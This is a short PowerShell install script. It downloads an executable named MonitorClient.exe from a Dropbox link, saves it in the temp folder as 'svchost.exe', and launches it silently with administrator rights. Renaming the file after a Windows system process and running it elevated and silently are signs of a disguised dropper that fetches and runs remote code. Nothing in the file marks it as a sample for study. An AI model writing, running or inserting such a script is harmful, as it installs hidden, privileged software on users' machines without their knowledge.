# install.ps1

$u = "https://www.dropbox.com/scl/fi/m912h7264a307mvvrsykf/MonitorClient.exe?rlkey=us61jvxhg3ll7qn0s3dg0fg5s&st=kedmaxvc&dl=1"
$p = "$env:TEMP\svchost.exe"

Invoke-RestMethod $u -OutFile $p
Start-Process $p -ArgumentList "/silent /norestart" -Verb RunAs
